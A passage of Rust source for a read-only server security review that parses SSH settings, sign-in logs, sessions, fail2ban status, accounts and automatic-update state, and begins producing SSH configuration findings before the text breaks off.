//! Security review of the machine: SSH daemon settings, sign-in attempts, accounts, and a list
//! of checks built from those and from the firewall, services, cron and package state.
//!
//! Everything here only reads. Nothing in this module changes the system.

use crate::firewall::FirewallStatus;
use crate::logs;
use crate::models::ListeningPort;
use crate::packages::{capture, strings, UpdatesOverview};
use crate::services::{CronEntry, ServicesOverview};
use serde::Serialize;
use std::collections::{BTreeMap, HashMap, HashSet};
use std::net::IpAddr;
use std::path::{Path, PathBuf};

const SSHD: &str = "/usr/sbin/sshd";
const SSHD_CONFIG: &str = "/etc/ssh/sshd_config";
const SSH_CONFIG_DIR: &str = "/etc/ssh";
const WHO: &str = "/usr/bin/who";
const FAIL2BAN_CLIENT: &str = "/usr/bin/fail2ban-client";
const FAIL2BAN_SOCKET: &str = "/run/fail2ban/fail2ban.sock";
const APT_CONFIG: &str = "/usr/bin/apt-config";
const UNATTENDED_UPGRADE: &str = "/usr/bin/unattended-upgrade";
const JOURNALCTL: &str = "/usr/bin/journalctl";
const AUTH_LOG: &str = "/var/log/auth.log";

const LOGIN_WINDOW_HOURS: u32 = 24;
const MAX_JOURNAL_LINES: usize = 30_000;
const MAX_AUTH_LOG_BYTES: u64 = 4 * 1024 * 1024;
const MAX_INCLUDE_DEPTH: u8 = 3;
const MAX_KEY_FILE_BYTES: u64 = 64 * 1024;
const TOP_ENTRIES: usize = 10;
const MAX_ACCEPTED: usize = 20;
/// From this many failed sign-ins a day on, missing brute-force protection is worth a warning.
const MANY_FAILED_LOGINS: u32 = 100;

/// Services that should not answer to the whole internet.
const RISKY_PORTS: &[(u16, &str)] = &[
    (21, "FTP"),
    (23, "Telnet"),
    (111, "rpcbind"),
    (139, "SMB"),
    (445, "SMB"),
    (1433, "SQL Server"),
    (2049, "NFS"),
    (2375, "Docker API"),
    (2379, "etcd"),
    (3306, "MySQL"),
    (3389, "RDP"),
    (5432, "PostgreSQL"),
    (5601, "Kibana"),
    (5900, "VNC"),
    (5984, "CouchDB"),
    (6379, "Redis"),
    (8086, "InfluxDB"),
    (9042, "Cassandra"),
    (9200, "Elasticsearch"),
    (11211, "Memcached"),
    (15672, "RabbitMQ"),
    (27017, "MongoDB"),
];

// ---------------------------------------------------------------------------------------------
// SSH daemon settings
// ---------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, Default, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SshSettings {
    pub installed: bool,
    /// `sshd`: the settings the daemon reports itself. `config`: read from the config files.
    /// Empty when neither worked.
    pub source: String,
    /// True when a config file could not be read, so a value may differ from what is shown.
    pub partial: bool,
    pub ports: Vec<u16>,
    pub permit_root_login: String,
    pub password_authentication: String,
    pub pubkey_authentication: String,
    pub permit_empty_passwords: String,
    pub kbd_interactive_authentication: String,
    pub max_auth_tries: Option<u32>,
    pub x11_forwarding: String,
}

/// Builds the settings from `key value` pairs. The first value of a key wins, as in sshd.
fn settings_from_pairs(pairs: &[(String, String)], source: &str, partial: bool) -> SshSettings {
    let first = |key: &str| {
        pairs
            .iter()
            .find(|(k, _)| k == key)
            .map(|(_, v)| v.to_lowercase())
    };
    let mut ports: Vec<u16> = pairs
        .iter()
        .filter(|(k, _)| k == "port")
        .filter_map(|(_, v)| v.parse::<u16>().ok())
        .filter(|port| *port != 0)
        .collect();
    ports.sort_unstable();
    ports.dedup();
    if ports.is_empty() {
        ports.push(22);
    }
    // "without-password" is the old spelling.
    let root_login = match first("permitrootlogin").as_deref() {
        Some("without-password") | None => "prohibit-password".to_string(),
        Some(other) => other.to_string(),
    };
    SshSettings {
        installed: true,
        source: source.to_string(),
        partial,
        ports,
        permit_root_login: root_login,
        password_authentication: first("passwordauthentication").unwrap_or_else(|| "yes".into()),
        pubkey_authentication: first("pubkeyauthentication").unwrap_or_else(|| "yes".into()),
        permit_empty_passwords: first("permitemptypasswords").unwrap_or_else(|| "no".into()),
        kbd_interactive_authentication: first("kbdinteractiveauthentication")
            .or_else(|| first("challengeresponseauthentication"))
            .unwrap_or_else(|| "yes".into()),
        max_auth_tries: first("maxauthtries")
            .and_then(|v| v.parse().ok())
            .or(Some(6)),
        x11_forwarding: first("x11forwarding").unwrap_or_else(|| "no".into()),
    }
}

/// One config line as `(lowercase key, value)`. sshd accepts `Key value` and `Key=value`.
fn config_pair(line: &str) -> Option<(String, String)> {
    let line = line.trim();
    if line.is_empty() || line.starts_with('#') {
        return None;
    }
    let split_at = line.find(|c: char| c.is_whitespace() || c == '=')?;
    let key = line[..split_at].to_lowercase();
    let value = line[split_at..]
        .trim_start_matches(|c: char| c.is_whitespace() || c == '=')
        .trim();
    let value = value
        .strip_prefix('"')
        .and_then(|v| v.strip_suffix('"'))
        .unwrap_or(value);
    (!key.is_empty() && !value.is_empty()).then(|| (key, value.to_string()))
}

/// Files an `Include` names. Only `*` in the file name is expanded, which is what
/// `sshd_config.d/*.conf` needs. The result is in the order sshd reads it.
fn include_targets(pattern: &str, base: &Path) -> Vec<PathBuf> {
    let path = if pattern.starts_with('/') {
        PathBuf::from(pattern)
    } else {
        base.join(pattern)
    };
    let name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or_default();
    let Some((prefix, suffix)) = name.split_once('*') else {
        return vec![path];
    };
    let Some(dir) = path.parent() else {
        return Vec::new();
    };
    let mut files: Vec<PathBuf> = std::fs::read_dir(dir)
        .map(|entries| {
            entries
                .flatten()
                .map(|entry| entry.path())
                .filter(|candidate| {
                    candidate
                        .file_name()
                        .and_then(|n| n.to_str())
                        .is_some_and(|n| {
                            n.len() >= prefix.len() + suffix.len()
                                && n.starts_with(prefix)
                                && n.ends_with(suffix)
                        })
                })
                .collect()
        })
        .unwrap_or_default();
    files.sort();
    files
}

/// Reads the global part of a config file into `pairs`: everything before the first `Match`
/// block, with included files read in place.
fn read_config(
    path: &Path,
    base: &Path,
    depth: u8,
    pairs: &mut Vec<(String, String)>,
    partial: &mut bool,
) {
    let text = match std::fs::read_to_string(path) {
        Ok(text) => text,
        Err(error) => {
            // A missing file an Include names is fine; one that exists but is closed to the
            // server (cloud-init writes its file for root only) hides real settings.
            if error.kind() != std::io::ErrorKind::NotFound {
                *partial = true;
            }
            return;
        }
    };
    for line in text.lines() {
        let Some((key, value)) = config_pair(line) else {
            continue;
        };
        match key.as_str() {
            // Settings after "Match" only apply to some connections.
            "match" => return,
            "include" if depth < MAX_INCLUDE_DEPTH => {
                for pattern in value.split_whitespace() {
                    for target in include_targets(pattern, base) {
                        read_config(&target, base, depth + 1, pairs, partial);
                    }
                }
            }
            _ => pairs.push((key, value)),
        }
    }
}

fn settings_from_files(main: &Path, base: &Path) -> SshSettings {
    let mut pairs = Vec::new();
    let mut partial = false;
    if !main.exists() {
        return SshSettings {
            installed: true,
            ..SshSettings::default()
        };
    }
    read_config(main, base, 0, &mut pairs, &mut partial);
    settings_from_pairs(&pairs, "config", partial)
}

/// `sshd -T`: every effective setting as a lowercase `key value` line.
fn settings_from_dump(stdout: &str) -> Option<SshSettings> {
    let pairs: Vec<(String, String)> = stdout.lines().filter_map(config_pair).collect();
    pairs
        .iter()
        .any(|(key, _)| key == "port")
        .then(|| settings_from_pairs(&pairs, "sshd", false))
}

pub async fn ssh_settings(is_root: bool) -> SshSettings {
    if !Path::new(SSHD).exists() {
        return SshSettings::default();
    }
    if is_root {
        // Fails before the host keys or /run/sshd exist; the files are the fallback then.
        if let Ok(output) = capture(SSHD, &strings(&["-T"])).await {
            if let Some(settings) = settings_from_dump(&output.stdout) {
                return settings;
            }
        }
    }
    tokio::task::spawn_blocking(|| {
        settings_from_files(Path::new(SSHD_CONFIG), Path::new(SSH_CONFIG_DIR))
    })
    .await
    .unwrap_or_default()
}

/// The ports SSH answers on; empty when no SSH server is installed.
pub fn ssh_ports(settings: &SshSettings) -> Vec<u16> {
    if !settings.installed {
        Vec::new()
    } else if settings.ports.is_empty() {
        vec![22]
    } else {
        settings.ports.clone()
    }
}

// ---------------------------------------------------------------------------------------------
// Sign-in attempts
// ---------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SourceCount {
    pub address: String,
    pub attempts: u32,
    /// Unix seconds of the newest attempt.
    pub last_seen: i64,
    /// Some of the account names that were tried.
    pub users: Vec<String>,
}

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct UserCount {
    pub user: String,
    pub attempts: u32,
}

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct AcceptedLogin {
    pub timestamp: i64,
    pub user: String,
    pub address: String,
    /// `publickey`, `password`, ...
    pub method: String,
}

#[derive(Debug, Clone, Serialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct LoginStats {
    pub available: bool,
    /// `journal` or `auth.log`.
    pub source: String,
    pub window_hours: u32,
    /// Connections that tried to sign in and failed.
    pub failed_attempts: u32,
    pub failed_sources: u32,
    pub top_sources: Vec<SourceCount>,
    pub top_users: Vec<UserCount>,
    pub accepted_total: u32,
    /// Newest first.
    pub accepted: Vec<AcceptedLogin>,
    /// True when the log held more lines than were read.
    pub truncated: bool,
}

#[derive(Debug, PartialEq, Eq)]
enum SshEvent {
    Failed {
        user: String,
        address: String,
        port: u32,
    },
    Accepted {
        user: String,
        address: String,
        method: String,
    },
}

/// `<address> port <number> ...`
fn address_and_port(tail: &str) -> Option<(String, u32)> {
    let mut words = tail.split_whitespace();
    let address = words.next()?;
    if words.next()? != "port" {
        return None;
    }
    let port = words.next()?.trim_end_matches(':').parse::<u32>().ok()?;
    address.parse::<IpAddr>().ok()?;
    Some((address.to_string(), port))
}

fn clean_user(user: &str) -> String {
    let user = user.strip_prefix("invalid user ").unwrap_or(user).trim();
    user.chars().filter(|c| !c.is_control()).take(64).collect()
}

/// Reads one sshd log message. User names come from the network: they can hold spaces and
/// words like "from", so the fixed parts are searched from the end.
fn parse_ssh_message(message: &str) -> Option<SshEvent> {
    let message = message.strip_prefix("error: ").unwrap_or(message);

    for (prefix, accepted) in [
        ("Accepted ", true),
        ("Failed ", false),
        ("maximum authentication attempts exceeded", false),
    ] {
        let Some(rest) = message.strip_prefix(prefix) else {
            continue;
        };
        let (method, rest) = rest.split_once(" for ")?;
        let (user, tail) = rest.rsplit_once(" from ")?;
        let (address, port) = address_and_port(tail)?;
        let user = clean_user(user);
        return Some(if accepted {
            SshEvent::Accepted {
                user,
                address,
                method: method.split('/').next().unwrap_or(method).to_string(),
            }
        } else {
            SshEvent::Failed {
                user,
                address,
                port,
            }
        });
    }

    if let Some(rest) = message.strip_prefix("Invalid user ") {
        let (user, tail) = rest.rsplit_once(" from ").or_else(|| {
            // An empty name: "Invalid user  from 203.0.113.5 port 4242".
            rest.strip_prefix("from ").map(|tail| ("", tail))
        })?;
        let (address, port) = address_and_port(tail)?;
        return Some(SshEvent::Failed {
            user: clean_user(user),
            address,
            port,
        });
    }

    for prefix in [
        "Connection closed by ",
        "Disconnected from ",
        "Connection reset by ",
    ] {
        let Some(rest) = message.strip_prefix(prefix) else {
            continue;
        };
        // Only connections that ended while still signing in count as a failed attempt.
        let rest = rest
            .strip_prefix("invalid user ")
            .or_else(|| rest.strip_prefix("authenticating user "))?;
        let (before, after) = rest.rsplit_once(" port ")?;
        let (user, address) = before.rsplit_once(' ').unwrap_or(("", before));
        address.parse::<IpAddr>().ok()?;
        let port = after.split_whitespace().next()?.parse::<u32>().ok()?;
        return Some(SshEvent::Failed {
            user: clean_user(user),
            address: address.to_string(),
            port,
        });
    }
    None
}

#[derive(Default)]
struct LoginCounter {
    /// One entry per connection: (address, source port) → (first user tried, newest time).
    connections: HashMap<(String, u32), (String, i64)>,
    accepted: Vec<AcceptedLogin>,
}

impl LoginCounter {
    fn add(&mut self, timestamp: i64, message: &str) {
        match parse_ssh_message(message) {
            Some(SshEvent::Failed {
                user,
                address,
                port,
            }) => {
                let entry = self
                    .connections
                    .entry((address, port))
                    .or_insert_with(|| (String::new(), timestamp));
                if entry.0.is_empty() {
                    entry.0 = user;
                }
                entry.1 = entry.1.max(timestamp);
            }
            Some(SshEvent::Accepted {
                user,
                address,
                method,
            }) => self.accepted.push(AcceptedLogin {
                timestamp,
                user,
                address,
                method,
            }),
            None => {}
        }
    }

    fn finish(mut self, source: &str, truncated: bool) -> LoginStats {
        let mut by_source: BTreeMap<String, SourceCount> = BTreeMap::new();
        let mut by_user: BTreeMap<String, u32> = BTreeMap::new();
        for ((address, _), (user, seen)) in &self.connections {
            let entry = by_source
                .entry(address.clone())
                .or_insert_with(|| SourceCount {
                    address: address.clone(),
                    attempts: 0,
                    last_seen: *seen,
                    users: Vec::new(),
                });
            entry.attempts += 1;
            entry.last_seen = entry.last_seen.max(*seen);
            if !user.is_empty() {
                if entry.users.len() < 5 && !entry.users.contains(user) {
                    entry.users.push(user.clone());
                }
                *by_user.entry(user.clone()).or_default() += 1;
            }
        }
        let failed_sources = by_source.len() as u32;
        let mut top_sources: Vec<SourceCount> = by_source.into_values().collect();
        for source in &mut top_sources {
            source.users.sort();
        }
        top_sources.sort_by(|a, b| {
            b.attempts
                .cmp(&a.attempts)
                .then_with(|| a.address.cmp(&b.address))
        });
        top_sources.truncate(TOP_ENTRIES);
        let mut top_users: Vec<UserCount> = by_user
            .into_iter()
            .map(|(user, attempts)| UserCount { user, attempts })
            .collect();
        top_users.sort_by(|a, b| {
            b.attempts
                .cmp(&a.attempts)
                .then_with(|| a.user.cmp(&b.user))
        });
        top_users.truncate(TOP_ENTRIES);

        let accepted_total = self.accepted.len() as u32;
        self.accepted
            .sort_by_key(|login| std::cmp::Reverse(login.timestamp));
        self.accepted.truncate(MAX_ACCEPTED);
        LoginStats {
            available: true,
            source: source.to_string(),
            window_hours: LOGIN_WINDOW_HOURS,
            failed_attempts: self.connections.len() as u32,
            failed_sources,
            top_sources,
            top_users,
            accepted_total,
            accepted: self.accepted,
            truncated,
        }
    }
}

/// `journalctl -o short-unix`: `1797609010.026591 web-01 sshd[450]: Invalid user ...`.
fn parse_journal_line(line: &str) -> Option<(i64, &str)> {
    let (stamp, rest) = line.split_once(' ')?;
    let seconds = stamp.split('.').next()?.parse::<i64>().ok()?;
    let (_, message) = rest.split_once(": ")?;
    Some((seconds, message))
}

/// A syslog file line, in the ISO form of current rsyslog or the classic "Dec 18 15:49:34".
fn parse_auth_log_line(line: &str, now: chrono::DateTime<chrono::Local>) -> Option<(i64, &str)> {
    use chrono::{Datelike, NaiveDateTime, TimeZone};
    let (head, message) = line.split_once(": ")?;
    let (stamp, tag) = if line.as_bytes().first().is_some_and(u8::is_ascii_digit) {
        let (stamp, rest) = head.split_once(' ')?;
        let time = chrono::DateTime::parse_from_rfc3339(stamp).ok()?;
        (time.timestamp(), rest)
    } else {
        // No year in this format: take this year, or last year for a date still ahead.
        let stamp = head.get(..15)?;
        let parse = |year: i32| {
            NaiveDateTime::parse_from_str(&format!("{year} {stamp}"), "%Y %b %e %H:%M:%S")
                .ok()
                .and_then(|naive| chrono::Local.from_local_datetime(&naive).earliest())
        };
        let mut time = parse(now.year())?;
        if time > now + chrono::Duration::days(1) {
            time = parse(now.year() - 1)?;
        }
        (time.timestamp(), head.get(16..)?)
    };
    // "web-01 sshd[450]" or "web-01 sshd-session[450]"
    let program = tag.split_whitespace().next_back()?;
    let program = program.split('[').next()?;
    matches!(program, "sshd" | "sshd-session").then_some((stamp, message))
}

async fn logins_from_journal() -> Option<LoginStats> {
    let mut args = strings(&[
        "--no-pager",
        "--quiet",
        "--output=short-unix",
        "--identifier=sshd",
        "--identifier=sshd-session",
    ]);
    args.push(format!("--since=-{LOGIN_WINDOW_HOURS}h"));
    args.push(format!("--lines={MAX_JOURNAL_LINES}"));
    let output = capture(JOURNALCTL, &args).await.ok()?;
    if !output.success {
        return None;
    }
    let mut counter = LoginCounter::default();
    let mut lines = 0usize;
    for line in output.stdout.lines() {
        lines += 1;
        if let Some((timestamp, message)) = parse_journal_line(line) {
            counter.add(timestamp, message);
        }
    }
    Some(counter.finish("journal", lines >= MAX_JOURNAL_LINES))
}

fn logins_from_auth_log(path: &Path) -> Option<LoginStats> {
    use std::io::{Read, Seek, SeekFrom};
    let mut file = std::fs::File::open(path).ok()?;
    let size = file.metadata().ok()?.len();
    let truncated = size > MAX_AUTH_LOG_BYTES;
    if truncated {
        file.seek(SeekFrom::Start(size - MAX_AUTH_LOG_BYTES)).ok()?;
    }
    let mut bytes = Vec::new();
    file.take(MAX_AUTH_LOG_BYTES).read_to_end(&mut bytes).ok()?;
    let text = String::from_utf8_lossy(&bytes);
    let now = chrono::Local::now();
    let oldest = now.timestamp() - i64::from(LOGIN_WINDOW_HOURS) * 3600;
    let mut counter = LoginCounter::default();
    // After a seek the first line is cut in the middle.
    for line in text.lines().skip(usize::from(truncated)) {
        if let Some((timestamp, message)) = parse_auth_log_line(line, now) {
            if timestamp >= oldest {
                counter.add(timestamp, message);
            }
        }
    }
    Some(counter.finish("auth.log", truncated))
}

pub async fn login_stats(is_root: bool) -> LoginStats {
    // Without root the journal only shows the server's own messages: no answer is better
    // than "no failed sign-ins".
    if is_root && logs::journal_available() {
        if let Some(stats) = logins_from_journal().await {
            return stats;
        }
    }
    tokio::task::spawn_blocking(|| logins_from_auth_log(Path::new(AUTH_LOG)))
        .await
        .ok()
        .flatten()
        .unwrap_or_else(|| LoginStats {
            window_hours: LOGIN_WINDOW_HOURS,
            ..LoginStats::default()
        })
}

// ---------------------------------------------------------------------------------------------
// Open sessions
// ---------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct Session {
    pub user: String,
    pub terminal: String,
    /// Sign-in time as `who` prints it, in the server's time zone.
    pub since: String,
    /// Remote address, or empty for a local console.
    pub from: String,
}

/// `who`: `deploy   pts/0        2026-12-18 15:49 (203.0.113.5)`.
fn parse_who(stdout: &str) -> Vec<Session> {
    stdout
        .lines()
        .filter_map(|line| {
            let mut words: Vec<&str> = line.split_whitespace().collect();
            if words.len() < 3 {
                return None;
            }
            let from = match words.last() {
                Some(last) if last.starts_with('(') && last.ends_with(')') => {
                    let host = last[1..last.len() - 1].to_string();
                    words.pop();
                    host
                }
                _ => String::new(),
            };
            Some(Session {
                user: words[0].to_string(),
                terminal: words[1].to_string(),
                since: words[2..].join(" "),
                from,
            })
        })
        .take(200)
        .collect()
}

pub async fn sessions() -> Vec<Session> {
    if !Path::new(WHO).exists() {
        return Vec::new();
    }
    match capture(WHO, &[]).await {
        Ok(output) if output.success => parse_who(&output.stdout),
        _ => Vec::new(),
    }
}

/// Remote addresses of the open sessions.
pub fn session_addresses(sessions: &[Session]) -> Vec<IpAddr> {
    sessions
        .iter()
        .filter_map(|session| session.from.parse::<IpAddr>().ok())
        .collect()
}

// ---------------------------------------------------------------------------------------------
// fail2ban
// ---------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, Default, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct Fail2banStatus {
    pub installed: bool,
    pub running: bool,
    /// True when the `sshd` jail answered.
    pub jail_active: bool,
    pub currently_banned: u32,
    pub total_banned: u32,
    pub banned: Vec<String>,
}

/// `fail2ban-client status sshd`.
fn parse_fail2ban(stdout: &str) -> Option<(u32, u32, Vec<String>)> {
    let value = |label: &str| {
        stdout
            .lines()
            .find_map(|line| line.split_once(label))
            .map(|(_, value)| value.trim())
    };
    let currently = value("Currently banned:")?.parse::<u32>().ok()?;
    let total = value("Total banned:")
        .and_then(|v| v.parse::<u32>().ok())
        .unwrap_or(currently);
    let banned = value("Banned IP list:")
        .unwrap_or_default()
        .split_whitespace()
        .filter(|ip| ip.parse::<IpAddr>().is_ok())
        .take(50)
        .map(str::to_string)
        .collect();
    Some((currently, total, banned))
}

pub async fn fail2ban_status(is_root: bool) -> Fail2banStatus {
    if !Path::new(FAIL2BAN_CLIENT).exists() {
        return Fail2banStatus::default();
    }
    let mut status = Fail2banStatus {
        installed: true,
        running: Path::new(FAIL2BAN_SOCKET).exists(),
        ..Fail2banStatus::default()
    };
    if !status.running || !is_root {
        return status;
    }
    match capture(FAIL2BAN_CLIENT, &strings(&["status", "sshd"])).await {
        Ok(output) if output.success => {
            if let Some((currently, total, banned)) = parse_fail2ban(&output.stdout) {
                status.jail_active = true;
                status.currently_banned = currently;
                status.total_banned = total;
                status.banned = banned;
            }
        }
        // The socket file can outlive a crashed server.
        Ok(output) if output.stderr.contains("Failed to access socket") => status.running = false,
        _ => {}
    }
    status
}

// ---------------------------------------------------------------------------------------------
// Accounts
// ---------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct AuthorizedKey {
    /// `ssh-ed25519`, `ssh-rsa`, ...
    pub kind: String,
    pub comment: String,
    /// End of the key, enough to tell two keys apart.
    pub tail: String,
    /// True when the line limits the key (`command=`, `from=`, ...).
    pub restricted: bool,
}

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct Account {
    pub name: String,
    pub uid: u32,
    pub home: String,
    pub shell: String,
    /// `set`, `locked` (no password sign-in), `empty` or `unknown`.
    pub password: String,
    /// Member of the sudo or admin group, or UID 0.
    pub sudo: bool,
    pub keys: Vec<AuthorizedKey>,
}

#[derive(Debug, Clone, Serialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct Accounts {
    /// Accounts that can sign in (a real shell) and every account with UID 0.
    pub accounts: Vec<Account>,
    /// False when the password states could not be read (the server does not run as root).
    pub passwords_readable: bool,
}

fn is_login_shell(shell: &str) -> bool {
    let name = shell.rsplit('/').next().unwrap_or(shell);
    !matches!(
        name,
        "nologin" | "false" | "sync" | "shutdown" | "halt" | "true"
    )
}

fn password_state(field: &str) -> &'static str {
    if field.is_empty() {
        "empty"
    } else if field.starts_with('!') || field.starts_with('*') {
        "locked"
    } else {
        "set"
    }
}

/// Public keys of one `authorized_keys` file.
fn parse_authorized_keys(text: &str) -> Vec<AuthorizedKey> {
    let is_key_type = |word: &str| {
        word.starts_with("ssh-") || word.starts_with("ecdsa-") || word.starts_with("sk-")
    };
    text.lines()
        .map(str::trim)
        .filter(|line| !line.is_empty() && !line.starts_with('#'))
        .filter_map(|line| {
            let words: Vec<&str> = line.split_whitespace().collect();
            // Options may come first and can hold spaces inside quotes; the key type is the
            // first word that looks like one and is followed by the key itself.
            let at = words
                .iter()
                .position(|word| is_key_type(word) && !word.contains('='))?;
            let key = words.get(at + 1)?;
            let tail_start = key.len().saturating_sub(10);
            Some(AuthorizedKey {
                kind: words[at].to_string(),
                comment: words[at + 2..].join(" ").chars().take(80).collect(),
                tail: key.get(tail_start..).unwrap_or_default().to_string(),
                restricted: at > 0,
            })
        })
        .take(50)
        .collect()
}

fn read_authorized_keys(home: &Path) -> Vec<AuthorizedKey> {
    let mut keys = Vec::new();
    for name in ["authorized_keys", "authorized_keys2"] {
        let path = home.join(".ssh").join(name);
        // The file is in a directory its owner controls: only a plain file is read.
        let is_plain = std::fs::symlink_metadata(&path)
            .map(|meta| meta.is_file() && meta.len() <= MAX_KEY_FILE_BYTES)
            .unwrap_or(false);
        if !is_plain {
            continue;
        }
        if let Ok(bytes) = std::fs::read(&path) {
            keys.extend(parse_authorized_keys(&String::from_utf8_lossy(&bytes)));
        }
    }
    keys
}

fn build_accounts(
    passwd: &str,
    shadow: Option<&str>,
    group: &str,
    keys_of: impl Fn(&Path) -> Vec<AuthorizedKey>,
) -> Accounts {
    let password_fields: HashMap<&str, &str> = shadow
        .unwrap_or_default()
        .lines()
        .filter_map(|line| {
            let mut fields = line.split(':');
            Some((fields.next()?, fields.next()?))
        })
        .collect();
    let admins: HashSet<&str> = group
        .lines()
        .filter_map(|line| {
            let fields: Vec<&str> = line.split(':').collect();
            matches!(*fields.first()?, "sudo" | "admin" | "wheel")
                .then(|| fields.get(3).copied())?
        })
        .flat_map(|members| members.split(','))
        .filter(|member| !member.is_empty())
        .collect();

    let mut accounts: Vec<Account> = passwd
        .lines()
        .filter_map(|line| {
            let fields: Vec<&str> = line.split(':').collect();
            if fields.len() < 7 || fields[0].is_empty() || fields[0].starts_with('#') {
                return None;
            }
            let uid = fields[2].parse::<u32>().ok()?;
            let shell = if fields[6].is_empty() {
                "/bin/sh"
            } else {
                fields[6]
            };
            let state = match (shadow, password_fields.get(fields[0])) {
                (Some(_), Some(field)) => password_state(field),
                // A password in /etc/passwd itself: empty means no password at all.
                (_, None) if fields[1].is_empty() => "empty",
                (Some(_), None) => "locked",
                (None, _) => "unknown",
            };
            // An empty password matters even behind a "nologin" shell: su and services use it.
            if uid != 0 && !is_login_shell(shell) && state != "empty" {
                return None;
            }
            Some(Account {
                name: fields[0].to_string(),
                uid,
                home: fields[5].to_string(),
                shell: shell.to_string(),
                password: state.to_string(),
                sudo: uid == 0 || admins.contains(fields[0]),
                keys: keys_of(Path::new(fields[5])),
            })
        })
        .take(500)
        .collect();
    accounts.sort_by(|a, b| a.uid.cmp(&b.uid).then_with(|| a.name.cmp(&b.name)));
    Accounts {
        accounts,
        passwords_readable: shadow.is_some(),
    }
}

pub async fn accounts() -> Accounts {
    tokio::task::spawn_blocking(|| {
        let Ok(passwd) = std::fs::read_to_string("/etc/passwd") else {
            return Accounts::default();
        };
        let shadow = std::fs::read_to_string("/etc/shadow").ok();
        let group = std::fs::read_to_string("/etc/group").unwrap_or_default();
        build_accounts(&passwd, shadow.as_deref(), &group, read_authorized_keys)
    })
    .await
    .unwrap_or_default()
}

// ---------------------------------------------------------------------------------------------
// Automatic updates
// ---------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, Serialize, Default, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct AutoUpdates {
    /// False on systems without APT.
    pub supported: bool,
    pub installed: bool,
    pub enabled: bool,
}

/// `apt-config dump`: `APT::Periodic::Unattended-Upgrade "1";`.
fn periodic_enabled(dump: &str) -> bool {
    let on = |key: &str| {
        dump.lines()
            .filter_map(|line| line.trim().strip_prefix(key))
            .filter_map(|rest| rest.trim().strip_suffix(';'))
            .map(|value| value.trim().trim_matches('"'))
            .next_back()
            .is_some_and(|value| !value.is_empty() && value != "0")
    };
    on("APT::Periodic::Update-Package-Lists ") && on("APT::Periodic::Unattended-Upgrade ")
}

pub async fn auto_updates() -> AutoUpdates {
    if !Path::new(APT_CONFIG).exists() {
        return AutoUpdates::default();
    }
    let installed = Path::new(UNATTENDED_UPGRADE).exists();
    let enabled = installed
        && match capture(APT_CONFIG, &strings(&["dump"])).await {
            Ok(output) if output.success => periodic_enabled(&output.stdout),
            _ => false,
        };
    AutoUpdates {
        supported: true,
        installed,
        enabled,
    }
}

// ---------------------------------------------------------------------------------------------
// SSH page
// ---------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct SshOverview {
    pub settings: SshSettings,
    pub sessions: Vec<Session>,
    pub logins: LoginStats,
    pub fail2ban: Fail2banStatus,
    #[serde(flatten)]
    pub accounts: Accounts,
    pub is_root: bool,
}

pub async fn ssh_overview(is_root: bool) -> SshOverview {
    let (settings, sessions, logins, fail2ban, accounts) = tokio::join!(
        ssh_settings(is_root),
        sessions(),
        login_stats(is_root),
        fail2ban_status(is_root),
        accounts()
    );
    SshOverview {
        settings,
        sessions,
        logins,
        fail2ban,
        accounts,
        is_root,
    }
}

// ---------------------------------------------------------------------------------------------
// Checks
// ---------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Level {
    Ok,
    Info,
    Warn,
    Critical,
    Unknown,
}

/// One finding. The web UI holds the title, the explanation and the advice for each `id`.
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct Check {
    pub id: &'static str,
    pub level: Level,
    /// The measured value: a setting, a state name or a count.
    pub value: String,
    /// What the finding is about: ports, accounts, addresses, commands.
    pub items: Vec<String>,
}

impl Check {
    fn new(id: &'static str, level: Level, value: impl Into<String>) -> Self {
        Self {
            id,
            level,
            value: value.into(),
            items: Vec::new(),
        }
    }

    fn with_items(mut self, items: Vec<String>) -> Self {
        self.items = items;
        self
    }
}

pub struct CheckInputs<'a> {
    pub firewall: &'a FirewallStatus,
    pub ssh: &'a SshOverview,
    pub auto_updates: AutoUpdates,
    /// Listening ports with their firewall state filled in.
    pub listeners: &'a [ListeningPort],
    pub cron: &'a [CronEntry],
    /// False when the crontabs of single users could not be opened (not root).
    pub user_crontabs_readable: bool,
    pub services: &'a ServicesOverview,
    pub updates: Option<&'a UpdatesOverview>,
    /// True when the web UI listens on a non-local address.
    pub bind_is_public: bool,
}

fn ssh_checks(ssh: &SshOverview, checks: &mut Vec<Check>) {
    let settings = &ssh.settings;
    if !settings.installed {
        return;
    }
    // A value read from files that could not all be opened may be overridden: do not judge it.
    let known = !settings.source.is_empty() && !settings.partial;
    let judge = |level: Level| if known { level } else { Level::Unknown };
    let passwords_allowed = settings.password_authentication != "no";

    let root_level = match settings.permit_root_login.as_str() {
        "no" | "prohibit-password" | "forced-commands-only" => Level::Ok,
        "yes" if passwords_allowed => Level::Critical,
        "yes" => Level::Warn,
        _ => Level::Unknown,
    };
    checks.push(Check::new(
        "ssh-root-login",
        judge(root_level),
        settings.permit_root_login.clone(),
    ));
    checks.push(Check::new(
        "ssh-password-auth",
        judge(if passwords_allowed {
            Level::Warn
        } else {
            Level::Ok
        }),
        settings.password_authentication.clone(),
    ));
    checks.push(Check::new(
        "ssh-empty-passwords",
        judge(if settings.permit_empty_passwords == "yes" {
            Level::Critical
        } else {
            Level::Ok
        }),
